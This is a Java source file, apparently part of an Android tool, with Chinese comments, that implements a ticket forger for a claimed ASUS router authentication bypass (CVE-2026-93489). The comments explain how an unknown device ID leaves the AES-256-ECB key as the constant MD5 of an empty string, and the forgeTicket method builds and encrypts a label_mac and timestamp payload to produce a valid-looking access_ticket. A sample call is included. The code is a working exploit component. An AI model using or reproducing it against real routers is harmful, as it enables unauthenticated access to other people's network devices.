package io.github.wlmosv_png.wpaforge.audit;

import java.nio.charset.StandardCharsets;
import java.util.Base64;

import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;

/**
 * ASUS CVE-2026-93489 的 access_ticket 伪造核心（纯逻辑，无 Android 依赖）。
 *
 * <h3>漏洞点（来自公开 PoC 的真实算法）<\/h3>
 * 未认证的 {@code asusrouter_request_access_token.cgi} 在收到一个**未知的
 * mobile_deviceid** 时，clientlist 里的密钥为空，于是 AES-256-ECB 的票密钥退化成
 * 常量 {@code MD5("")} 的十六进制串（{@code D41D8CD98F00B204E9800998ECF8427E}）。
 * 于是攻击者可以自己造票：
 *
 * <pre>
 *   plaintext = {"label_mac":"&lt;label&gt;","timestamp":&lt;unix秒&gt;}   // 紧凑 JSON
 *   ticket    = base64( AES-256-ECB( key=ASCII("D41D8CD98F00B204E9800998ECF8427E"), plaintext ) )
 * <\/pre>
 *
 * 填充为 PKCS#7（Java 的 AES/ECB/PKCS5Padding 对 16 字节分组即 PKCS#7）。
 *
 * <p>本类只做「造票」这一件事，纯函数、可离线对拍验证。
 */
public final class AsusTicketForge {

    /** 漏洞常量：MD5("") 的十六进制串，当作 AES-256 密钥的 32 个 ASCII 字节。 */
    public static final byte[] KEY =
            "D41D8CD98F00B204E9800998ECF8427E".getBytes(StandardCharsets.US_ASCII);

    private AsusTicketForge() {}

    /** 按 label_mac + 时间戳（unix 秒）造一张 access_ticket（base64）。 */
    public static String forgeTicket(String labelMac, long timestamp) {
        String payload = "{\"label_mac\":\"" + labelMac + "\",\"timestamp\":" + timestamp + "}";
        try {
            Cipher c = Cipher.getInstance("AES/ECB/PKCS5Padding");
            c.init(Cipher.ENCRYPT_MODE, new SecretKeySpec(KEY, "AES"));
            byte[] ct = c.doFinal(payload.getBytes(StandardCharsets.UTF_8));
            return Base64.getEncoder().encodeToString(ct);
        } catch (Exception e) {
            throw new RuntimeException("AES init failed", e);
        }
    }

    // 桌面自测入口（不进 App 流程）。
    public static void main(String[] a) {
        System.out.println(forgeTicket("04D4C4AABBCC", 1730000000L));
    }
}